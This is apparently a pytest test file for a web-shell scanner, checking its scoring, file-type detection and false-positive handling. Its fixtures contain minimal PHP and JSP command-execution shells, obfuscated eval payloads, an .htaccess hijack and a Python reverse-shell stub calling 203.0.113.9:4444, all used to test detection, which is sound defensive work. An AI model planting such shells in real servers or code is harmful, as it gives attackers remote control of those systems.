"""Tests for the scoring pipeline and the fixture corpora.

The two corpus tests are the important ones here: they assert that every
synthetic shell is found and that no clean file crosses the default reporting
threshold. They are the regression guard for rule tuning.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from shellsweep.hunt.heuristics import Signal
from shellsweep.hunt.scanner import (
    LEVEL_HIGH,
    LEVEL_LOW,
    LEVEL_MEDIUM,
    SCORE_MAX,
    Finding,
    RuleSet,
    ScanResult,
    combine,
    diff_findings,
    level_for_score,
    load_baseline,
    scan,
    write_baseline,
)

DEFAULT_THRESHOLD = 25


def test_level_boundaries() -> None:
    assert level_for_score(0) == LEVEL_LOW
    assert level_for_score(24) == LEVEL_LOW
    assert level_for_score(25) == LEVEL_MEDIUM
    assert level_for_score(59) == LEVEL_MEDIUM
    assert level_for_score(60) == LEVEL_HIGH
    assert level_for_score(100) == LEVEL_HIGH


def test_combine_sums_weights() -> None:
    score, reasons = combine(
        [
            Signal("a", "first", 30),
            Signal("b", "second", 20),
        ]
    )
    assert score == 50
    assert [reason.rule_id for reason in reasons] == ["a", "b"]


def test_combine_keeps_only_the_heaviest_instance_of_a_rule() -> None:
    score, reasons = combine([Signal("a", "weak", 10), Signal("a", "strong", 40)])
    assert score == 40
    assert len(reasons) == 1
    assert reasons[0].description == "strong"


def test_combine_caps_at_max_score() -> None:
    score, _ = combine(Signal(f"r{i}", "d", 40) for i in range(10))
    assert score == SCORE_MAX


def test_combine_discounts_overlapping_rules_on_one_line() -> None:
    """Two rules describing the same call are one piece of evidence."""
    score, _ = combine(
        [
            Signal("php.obfuscation.decode_to_eval", "eval of a decoded value", 40, line=3),
            Signal("php.eval", "eval of a value", 25, line=3),
        ]
    )
    assert score == 46  # 40 + 0.25 * 25


def test_combine_keeps_rules_from_different_lines() -> None:
    score, _ = combine(
        [
            Signal("php.eval", "eval", 25, line=3),
            Signal("php.command_exec", "command", 15, line=5),
        ]
    )
    assert score == 40


def test_combine_caps_context_only_at_medium() -> None:
    score, reasons = combine(
        [
            Signal("context.code_in_untrusted_dir", "uploads", 50),
            Signal("context.disguised_filename", "double extension", 40),
        ]
    )
    assert score == 59
    assert all(reason.rule_id.startswith("context.") for reason in reasons)


def test_scan_marks_a_context_only_finding(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"backup/readme.php": '<?php echo "hello";\n'})
    finding = next(f for f in scan(root, ruleset=ruleset, min_score=1).findings)
    assert finding.context_only is True
    assert finding.level == LEVEL_MEDIUM
    assert finding.score < 60


def test_suspicious_corpus_is_detected(suspicious_dir: Path, ruleset: RuleSet) -> None:
    """Every fixture shaped like a shell must clear the default threshold."""
    result = scan(suspicious_dir, ruleset=ruleset, min_score=1)
    flagged = {finding.path.replace("\\", "/") for finding in result.findings}
    expected = {
        "cache/block.php",
        "uploads/2024/image.php",
        "uploads/2024/logo.php.gif",
        "eval_decoded.php",
        ".htaccess",
    }
    assert expected <= flagged, f"missed: {expected - flagged}"


def test_clean_corpus_has_no_default_findings(clean_dir: Path, ruleset: RuleSet) -> None:
    """No legitimate file may cross the default reporting threshold."""
    result = scan(clean_dir, ruleset=ruleset, min_score=DEFAULT_THRESHOLD)
    assert result.findings == [], [finding.path for finding in result.findings]


def test_clean_corpus_scores_stay_low(clean_dir: Path, ruleset: RuleSet) -> None:
    result = scan(clean_dir, ruleset=ruleset, min_score=1)
    for finding in result.findings:
        assert finding.level == LEVEL_LOW, f"{finding.path} scored {finding.score}"


def test_scan_json_includes_unreadable_paths() -> None:
    """The table points the operator at --json for this detail, so it must exist."""
    from shellsweep.hunt.walker import WalkStats

    result = ScanResult(
        root="/srv/www",
        findings=[],
        rules_loaded=1,
        stats=WalkStats(),
        duration=0.1,
        errors=["unreadable: locked.php"],
    )
    assert result.as_dict()["errors"] == ["unreadable: locked.php"]


def test_a_file_without_an_extension_is_scanned_when_it_holds_php(
    make_tree, ruleset: RuleSet
) -> None:
    """A shell uploaded as ``shell`` must not be invisible to the type filter."""
    root = make_tree({"shell": "<?php system($_GET['c']); ?>\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert [finding.path for finding in result.findings] == ["shell"]
    assert result.stats.scanned == 1


def test_a_file_with_an_unknown_extension_is_scanned_when_it_holds_php(
    make_tree, ruleset: RuleSet
) -> None:
    root = make_tree({"payload.weird": "<?php eval($_POST['c']); ?>\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert [finding.path for finding in result.findings] == ["payload.weird"]


def test_a_shebang_makes_an_extensionless_file_scannable(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"runme": "#!/bin/sh\necho hello\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert result.stats.scanned == 1
    assert result.stats.skipped_type == 0


def test_a_file_that_only_looks_like_code_is_still_skipped(make_tree, ruleset: RuleSet) -> None:
    """Innocent files with no extension stay out of the scan and the counters."""
    root = make_tree(
        {
            "LICENSE": "MIT License\n\nPermission is hereby granted.\n",
            "Makefile": "all:\n\techo hi\n",
            "notes.weird": "plain notes\n",
            "app.js": "var x = 1;\n",
        }
    )
    result = scan(root, ruleset=ruleset, min_score=1)
    assert result.findings == []
    assert result.stats.scanned == 1
    assert result.stats.skipped_type == 3


def test_an_explicit_extension_list_does_not_sniff_unknown_files(
    make_tree, ruleset: RuleSet
) -> None:
    """``--ext`` asks for exactly those types, so nothing else is read."""
    root = make_tree(
        {
            "shell": "<?php system($_GET['c']); ?>\n",
            "plain.php": "<?php echo 'ok';\n",
        }
    )
    result = scan(root, ruleset=ruleset, min_score=1, extensions=frozenset({"php"}))
    assert result.findings == []
    assert result.stats.skipped_type == 1


def test_media_and_text_files_with_php_are_still_reported(make_tree, ruleset: RuleSet) -> None:
    """The extension filter already covers a renamed shell; keep it that way."""
    root = make_tree(
        {
            "fake.jpg": "<?php system($_GET['c']); ?>\n",
            "page.txt": "<?php eval($_POST['c']); ?>\n",
        }
    )
    result = scan(root, ruleset=ruleset, min_score=1)
    assert {finding.path for finding in result.findings} == {"fake.jpg", "page.txt"}


def test_a_one_line_shell_reaches_high_without_context(make_tree, ruleset: RuleSet) -> None:
    """The canonical upload shell must fail ``--fail-on high`` on content alone.

    ``eval($_POST['c'])`` and ``system($_GET['c'])`` are the two shapes of the
    most common dropped shell. Neither lives in an upload directory or carries
    a disguised name, so the content score is the only evidence there is, and
    it has to reach HIGH on its own.
    """
    root = make_tree(
        {
            "eval.php": '<?php eval($_POST["c"]); ?>\n',
            "system.php": "<?php system($_GET['c']); ?>\n",
        }
    )
    result = scan(root, ruleset=ruleset, min_score=60)
    found = {finding.path: finding for finding in result.findings}
    assert set(found) == {"eval.php", "system.php"}
    for finding in found.values():
        assert finding.context_only is False
        assert finding.level == LEVEL_HIGH, finding.score


def test_disguised_config_backup_is_only_low(
    clean_dir: Path, suspicious_dir: Path, ruleset: RuleSet
) -> None:
    """A config file with a .bak suffix is untidy, not malicious."""
    result = scan(suspicious_dir, ruleset=ruleset, min_score=1)
    by_path = {finding.path: finding for finding in result.findings}
    backup = by_path.get("wp-config.php.bak")
    assert backup is not None
    assert backup.level == LEVEL_LOW


def test_context_checks_can_be_disabled(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"uploads/x.php": "<?php echo 1;\n"})
    with_context = scan(root, ruleset=ruleset, min_score=1)
    without = scan(root, ruleset=ruleset, min_score=1, enable_context=False)
    assert with_context.findings
    assert not without.findings


def test_php_heuristics_do_not_run_on_javascript(make_tree, ruleset: RuleSet) -> None:
    """A minified bundle's ``$$name`` is not a PHP variable variable."""
    root = make_tree({"bundle.js": "var $$t = {a: 1};\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = [reason for finding in result.findings for reason in finding.reasons]
    php_shaped = [
        reason.rule_id
        for reason in reasons
        if reason.rule_id.startswith("heuristic.")
        and reason.rule_id != "heuristic.high_entropy_blob"
    ]
    assert php_shaped == []


def test_taint_flow_outranks_a_lone_dangerous_call(make_tree, ruleset: RuleSet) -> None:
    root = make_tree(
        {
            "plain.php": "<?php system($fixed_command);\n",
            "tainted.php": "<?php system($_GET['c']);\n",
        }
    )
    result = scan(root, ruleset=ruleset, min_score=1)
    by_path = {finding.path: finding.score for finding in result.findings}
    assert by_path["tainted.php"] > by_path["plain.php"]


def test_min_score_filters_output(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"a.php": "<?php $x = base64_decode($y);\n"})
    assert scan(root, ruleset=ruleset, min_score=1).findings
    assert not scan(root, ruleset=ruleset, min_score=90).findings


def test_findings_are_sorted_by_score_descending(make_tree, ruleset: RuleSet) -> None:
    root = make_tree(
        {
            "low.php": "<?php system($x);\n",
            "high.php": "<?php eval(gzinflate(base64_decode($p)));\n",
        }
    )
    result = scan(root, ruleset=ruleset, min_score=1)
    scores = [finding.score for finding in result.findings]
    assert scores == sorted(scores, reverse=True)


def test_scan_rejects_a_file_path(ruleset: RuleSet, tmp_path) -> None:
    target = tmp_path / "file.php"
    target.write_text("<?php\n", encoding="utf-8")
    with pytest.raises(FileNotFoundError):
        scan(target, ruleset=ruleset)


def test_scan_counts_match_findings(suspicious_dir: Path, ruleset: RuleSet) -> None:
    result = scan(suspicious_dir, ruleset=ruleset, min_score=1)
    counts = result.counts
    assert sum(counts.values()) == len(result.findings)


def test_binary_file_content_is_not_treated_as_source(make_tree, ruleset: RuleSet) -> None:
    """A JPEG's bytes are high entropy; that must not become a finding."""
    import base64
    import os

    payload = base64.b64encode(os.urandom(4000)).decode()
    root = make_tree({"assets/photo.jpg": payload})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert result.findings == []


def test_polyglot_image_is_flagged(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"uploads/logo.png": "GIF89a<?php echo 1;\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert any(finding.path == "uploads/logo.png" for finding in result.findings)


def test_polyglot_is_scored_once(make_tree, ruleset: RuleSet) -> None:
    """The polyglot rule and the embedded-source check describe one file.

    A valid image header followed by PHP trips both, and charging the file for
    each would let one construct inflate a score the same way repeating a call
    used to. The header is the stronger evidence, so it speaks for the file.
    """
    root = make_tree({"uploads/logo.gif": "GIF89a<?php system($_GET['c']);\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    finding = next(f for f in result.findings if f.path == "uploads/logo.gif")
    ids = {reason.rule_id for reason in finding.reasons}
    assert "context.polyglot" in ids
    assert "heuristic.php_in_binary_file" not in ids


def test_php_renamed_to_an_image_extension_is_flagged(make_tree, ruleset: RuleSet) -> None:
    """A shell renamed ``avatar.jpg`` carries no header to give it away.

    Every check the scanner has for media files looks at the header, so without
    a content pass a renamed shell is invisible: the extension filter, the MIME
    check and the polyglot rule all let it through. This is the shape that must
    still reach the report.
    """
    root = make_tree({"uploads/avatar.jpg": "<?php $c = $_POST['c'];\nsystem($c);\n"})
    result = scan(root, ruleset=ruleset, min_score=DEFAULT_THRESHOLD)
    assert [finding.path for finding in result.findings] == ["uploads/avatar.jpg"]


def test_php_renamed_to_an_archive_extension_is_flagged(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"files/site.zip": "<?php eval(gzinflate(base64_decode($_GET['p'])));\n"})
    result = scan(root, ruleset=ruleset, min_score=DEFAULT_THRESHOLD)
    assert [finding.path for finding in result.findings] == ["files/site.zip"]


def test_a_media_mention_of_php_is_not_an_embedded_shell(make_tree, ruleset: RuleSet) -> None:
    """Bytes that merely contain a tag are not source.

    An archive holding a document about PHP will carry the text ``<?php``. The
    embedded-source check requires a tag that starts a line, a request
    superglobal, or ``eval`` of a decoder, so a quoted example stays quiet.
    """
    prose = "Deploying: see the guide, which shows <?php echo 'hi'; ?> inline.\n"
    root = make_tree({"files/readme.txt": prose, "assets/logo.gif": prose})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = [reason.rule_id for finding in result.findings for reason in finding.reasons]
    assert "heuristic.php_in_binary_file" not in reasons


def test_binary_sniffing_can_be_narrowed_by_extension(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"uploads/logo.png": "GIF89a<?php echo 1;\n"})
    result = scan(root, ruleset=ruleset, min_score=1, extensions=frozenset({"php"}))
    assert result.findings == []


def test_finding_paths_use_forward_slashes(make_tree, ruleset: RuleSet) -> None:
    """A baseline written on one platform has to match a run on another."""
    root = make_tree({"uploads/2024/x.php": "<?php system($_GET['c']);\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert [finding.path for finding in result.findings] == ["uploads/2024/x.php"]


def test_permission_checks_are_skipped_without_posix_modes(
    make_tree, ruleset: RuleSet, monkeypatch
) -> None:
    """Windows reports a synthetic mode, so it must not become a finding."""
    from shellsweep.hunt import context as context_mod

    monkeypatch.setattr(context_mod, "posix_permissions_available", lambda: False)
    root = make_tree({"uploads/x.php": "<?php echo 1;\n"})
    (root / "uploads" / "x.php").chmod(0o777)

    reasons = {
        reason.rule_id
        for finding in scan(root, ruleset=ruleset, min_score=1).findings
        for reason in finding.reasons
    }
    assert "context.world_writable" not in reasons


def test_walker_skips_symlinks(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"real.php": "<?php system($_GET['a']);\n"})
    link = root / "loop.php"
    try:
        link.symlink_to(root / "real.php")
    except (OSError, NotImplementedError):
        pytest.skip("symlinks unsupported on this platform")
    result = scan(root, ruleset=ruleset, min_score=1)
    assert {finding.path for finding in result.findings} == {"real.php"}


def test_walker_follows_symlinked_directories(tmp_path, ruleset: RuleSet) -> None:
    """``--follow-symlinks`` has to cover directory links, not just file links."""
    root = tmp_path / "root"
    outside = tmp_path / "outside"
    root.mkdir()
    outside.mkdir()
    (outside / "ext.php").write_text("<?php system($_GET['c']);\n", encoding="utf-8")
    try:
        (root / "linked").symlink_to(outside, target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("directory symlinks unsupported on this platform")

    assert scan(root, ruleset=ruleset, min_score=1).findings == []

    followed = scan(root, ruleset=ruleset, min_score=1, follow_symlinks=True)
    assert {finding.path for finding in followed.findings} == {"linked/ext.php"}


def test_walker_follow_symlinks_terminates_on_a_loop(tmp_path, ruleset: RuleSet) -> None:
    """A link back to the root must be skipped instead of walked forever."""
    root = tmp_path / "root"
    root.mkdir()
    (root / "real.php").write_text("<?php system($_GET['a']);\n", encoding="utf-8")
    try:
        (root / "loop").symlink_to(root, target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("directory symlinks unsupported on this platform")

    result = scan(root, ruleset=ruleset, min_score=1, follow_symlinks=True)
    assert {finding.path for finding in result.findings} == {"real.php"}
    assert result.stats.skipped_symlink >= 1


def test_walker_skips_oversized_files(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"big.php": "<?php system($_GET['a']);\n" + "x" * 5000})
    result = scan(root, ruleset=ruleset, min_score=1, max_bytes=100)
    assert result.findings == []
    assert result.stats.skipped_size == 1


def test_walker_prunes_excluded_directories(make_tree, ruleset: RuleSet) -> None:
    root = make_tree({"vendor/lib.php": "<?php system($_GET['a']);\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert result.findings == []


def test_backup_suffix_maps_to_underlying_extension(make_tree, ruleset: RuleSet) -> None:
    """foo.php.bak must be scanned as PHP, not skipped as an unknown type."""
    root = make_tree({"config.php.bak": "<?php eval(gzinflate(base64_decode($p)));\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    assert result.findings


def test_user_ini_is_scanned(make_tree, ruleset: RuleSet) -> None:
    """``auto_prepend_file`` is a code-execution vector with its own rule.

    ``.user.ini`` has no ``Path.suffix``, so the walker has to name the file
    explicitly. While it did not, the shell.user_ini rule existed and could
    never fire.
    """
    root = make_tree({".user.ini": "auto_prepend_file=/wp-content/uploads/x.php\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = {reason.rule_id for finding in result.findings for reason in finding.reasons}
    assert "shell.user_ini" in reasons


def test_payload_in_css_and_svg_is_scanned(make_tree, ruleset: RuleSet) -> None:
    """Both are served as text and are cheap places to hide a payload."""
    root = make_tree(
        {
            "assets/theme.css": "body{color:red}\n<?php system($_GET['c']); ?>\n",
            "assets/logo.svg": "<svg><?php system($_GET['c']); ?></svg>\n",
        }
    )
    flagged = {finding.path for finding in scan(root, ruleset=ruleset, min_score=1).findings}
    assert flagged == {"assets/theme.css", "assets/logo.svg"}


def test_payload_appended_past_the_head_window_is_flagged(tmp_path, ruleset: RuleSet) -> None:
    """A shell appended to a real image sits past the first window.

    Only the first 8 KiB of a media file used to be read, so a payload added
    after the image data of an ordinary photo was invisible: the header is a
    valid GIF, the extension is .gif, and the bytes that matter are at the end
    of the file.
    """
    target = tmp_path / "assets" / "photo.gif"
    target.parent.mkdir(parents=True)
    target.write_bytes(b"GIF89a" + b"\x00" * 40000 + b"<?php system($_GET['c']); ?>")

    result = scan(tmp_path, ruleset=ruleset, min_score=DEFAULT_THRESHOLD)
    assert [finding.path for finding in result.findings] == ["assets/photo.gif"]


def test_large_media_without_a_payload_stays_quiet(tmp_path, ruleset: RuleSet) -> None:
    """Reading the tail must not turn ordinary image bytes into findings."""
    target = tmp_path / "assets" / "photo.jpg"
    target.parent.mkdir(parents=True)
    target.write_bytes(b"\xff\xd8\xff\xe0" + bytes(range(256)) * 300)

    assert scan(tmp_path, ruleset=ruleset, min_score=1).findings == []


def test_commented_out_shell_call_does_not_score(make_tree, ruleset: RuleSet) -> None:
    """A docblock is not code, and a commented call is never executed.

    Documentation that quotes ``system($_GET['cmd'])`` used to reach medium on
    the strength of the regex rule alone, so a security note or a tutorial in
    the tree looked like an incident.
    """
    root = make_tree(
        {
            "docs.php": (
                "<?php\n"
                "/**\n"
                " * Never write system($_GET['cmd']) or eval(base64_decode($x)).\n"
                " */\n"
                "echo 'hello';\n"
            )
        }
    )
    assert scan(root, ruleset=ruleset, min_score=1).findings == []


def test_prose_that_names_a_superglobal_stays_quiet(make_tree, ruleset: RuleSet) -> None:
    """A note that writes ``$_GET['x']`` in a sentence is not a payload.

    A readme, a changelog, or a security note in the tree names request
    superglobals in prose. The ``shell.php_in_static_file`` rule matched the
    superglobal alone, so ordinary text files reached medium with no PHP in
    them. The pattern now needs a PHP open tag on the same line.
    """
    root = make_tree(
        {
            "readme.txt": (
                "Security notes\n"
                "Never pass $_GET['file'] straight to include().\n"
                "A shell looks like eval($_POST['c']).\n"
            )
        }
    )
    assert scan(root, ruleset=ruleset, min_score=1).findings == []


def test_a_superglobal_inside_a_php_tag_in_a_text_file_is_flagged(
    make_tree, ruleset: RuleSet
) -> None:
    """A payload renamed ``.txt`` still carries an open tag before the read."""
    root = make_tree({"notes.txt": "<?php system($_GET['c']); ?>\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = {reason.rule_id for finding in result.findings for reason in finding.reasons}
    assert "shell.php_in_static_file" in reasons


def test_default_wordpress_htaccess_is_not_a_hijack(make_tree, ruleset: RuleSet) -> None:
    """The front-controller rewrite is the shape of a healthy WordPress site."""
    root = make_tree(
        {
            ".htaccess": (
                "# BEGIN WordPress\n"
                "<IfModule mod_rewrite.c>\n"
                "RewriteEngine On\n"
                "RewriteRule ^index\\.php$ - [L]\n"
                "RewriteCond %{REQUEST_FILENAME} !-f\n"
                "RewriteRule . /index.php [L]\n"
                "</IfModule>\n"
            )
        }
    )
    assert scan(root, ruleset=ruleset, min_score=1).findings == []


def test_htaccess_rewrite_to_an_image_is_flagged(make_tree, ruleset: RuleSet) -> None:
    """A rewrite that serves an image as code is still a hijack."""
    root = make_tree({".htaccess": "RewriteEngine On\nRewriteRule . shell.jpg [L]\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = {reason.rule_id for finding in result.findings for reason in finding.reasons}
    assert "shell.htaccess_rewrite_hijack" in reasons


def test_inline_base64_asset_is_not_an_entropy_blob(make_tree, ruleset: RuleSet) -> None:
    """A CSS sprite is base64 and high entropy, and is not a payload."""
    import base64
    import os

    blob = base64.b64encode(os.urandom(900)).decode()
    root = make_tree(
        {
            "assets/theme.css": (
                ".icon{background:url(data:image/png;base64," + blob + ") no-repeat;}\n"
            )
        }
    )
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = {reason.rule_id for finding in result.findings for reason in finding.reasons}
    assert "heuristic.high_entropy_blob" not in reasons


def test_a_plain_base64_blob_still_scores(make_tree, ruleset: RuleSet) -> None:
    """Removing the data-URI case must not hide a real payload blob."""
    import base64
    import os

    blob = base64.b64encode(os.urandom(900)).decode()
    root = make_tree({"payload.php": "<?php\n$data = '" + blob + "';\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = {reason.rule_id for finding in result.findings for reason in finding.reasons}
    assert "heuristic.high_entropy_blob" in reasons


def test_python_socket_client_is_not_a_reverse_shell(make_tree, ruleset: RuleSet) -> None:
    """A plain TCP client is not a backdoor."""
    client = (
        "import socket\n"
        "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "s.connect((host, port))\n"
    )
    root = make_tree({"tools/netprobe.py": client})
    reasons = {
        reason.rule_id
        for finding in scan(root, ruleset=ruleset, min_score=1).findings
        for reason in finding.reasons
    }
    assert "shell.reverse_connect" not in reasons


def test_python_reverse_shell_is_flagged(make_tree, ruleset: RuleSet) -> None:
    """A socket that hands off to a shell is still a finding."""
    backdoor = (
        "import socket, os, subprocess\n"
        "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "s.connect(('203.0.113.9', 4444))\n"
        "os.dup2(s.fileno(), 0)\n"
    )
    root = make_tree({"tools/svc.py": backdoor})
    reasons = {
        reason.rule_id
        for finding in scan(root, ruleset=ruleset, min_score=1).findings
        for reason in finding.reasons
    }
    assert "shell.reverse_connect" in reasons


def test_text_that_names_a_decoded_eval_stays_quiet(make_tree, ruleset: RuleSet) -> None:
    """Release notes that quote a decoder call are prose."""
    notes = "Release notes\n- a file that hides code in eval(base64_decode($x)) is found\n"
    root = make_tree({"notes/CHANGELOG.txt": notes})
    assert scan(root, ruleset=ruleset, min_score=1).findings == []


def test_login_session_write_is_only_a_hint(make_tree, ruleset: RuleSet) -> None:
    """Every hand-written login form sets a session flag."""
    root = make_tree({"login.php": "<?php\n$_SESSION['logged'] = 1;\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    reasons = {reason.rule_id for finding in result.findings for reason in finding.reasons}
    assert "shell.session_flag_write" in reasons
    assert not scan(root, ruleset=ruleset, min_score=DEFAULT_THRESHOLD).findings


def test_riff_subtype_decides_the_media_format() -> None:
    """WAV and AVI share the RIFF header; only their subtype differs."""
    from shellsweep.hunt.context import check_magic

    wav = b"RIFF" + b"\x00\x00\x00\x00" + b"WAVEfmt " + b"\x00" * 20
    avi = b"RIFF" + b"\x00\x00\x00\x00" + b"AVI LIST" + b"\x00" * 20
    webp = b"RIFF" + b"\x00\x00\x00\x00" + b"WEBPVP8 " + b"\x00" * 20
    cases = ((wav, "wav", "wav"), (avi, "avi", "avi"), (webp, "webp", "webp"))
    for head, suffix, expected in cases:
        result = check_magic(head, suffix)
        assert result.detected == expected
        assert not result.mismatch


def test_jsp_page_in_uploads_is_flagged(make_tree, ruleset: RuleSet) -> None:
    """A JSP shell executes on its server the way a PHP one does."""
    root = make_tree(
        {"uploads/2024/shell.jsp": ('Runtime.getRuntime().exec(request.getParameter("cmd"));\n')}
    )
    result = scan(root, ruleset=ruleset, min_score=DEFAULT_THRESHOLD)
    assert [finding.path for finding in result.findings] == ["uploads/2024/shell.jsp"]


def test_diff_reports_only_new_or_worse() -> None:
    baseline = [
        Finding("known.php", 70, LEVEL_HIGH),
        Finding("fixed.php", 40, LEVEL_MEDIUM),
    ]
    current = [
        Finding("known.php", 70, LEVEL_HIGH),
        Finding("new.php", 80, LEVEL_HIGH),
        Finding("fixed.php", 90, LEVEL_HIGH),
    ]
    changed = {finding.path for finding in diff_findings(current, baseline)}
    assert changed == {"new.php", "fixed.php"}


def test_baseline_round_trip(make_tree, ruleset: RuleSet, tmp_path) -> None:
    root = make_tree({"shell.php": "<?php system($_GET['a']);\n"})
    result = scan(root, ruleset=ruleset, min_score=1)
    target = tmp_path / "baseline.json"
    write_baseline(result, target)
    restored = load_baseline(target)
    assert {finding.path for finding in restored} == {finding.path for finding in result.findings}
    assert restored[0].score == result.findings[0].score


@pytest.mark.parametrize(
    "document",
    [
        "not json at all",
        "[]",
        '{"findings": {"a": 1}}',
        '{"findings": "oops"}',
        '{"findings": [{"score": 5}]}',
        '{"findings": [{"path": "a.php", "score": "NaN"}]}',
    ],
)
def test_malformed_baseline_raises_value_error(tmp_path, document: str) -> None:
    """A baseline is JSON a human may edit, so its shape is not trustworthy.

    Every one of these is either valid JSON or close to it, and each used to
    escape as a raw ``KeyError`` or ``TypeError``. The CLI catches ValueError
    and exits 2; it does not catch those, so the operator got a traceback and
    the documented exit code was wrong.
    """
    path = tmp_path / "baseline.json"
    path.write_text(document, encoding="utf-8")
    with pytest.raises(ValueError):
        load_baseline(path)
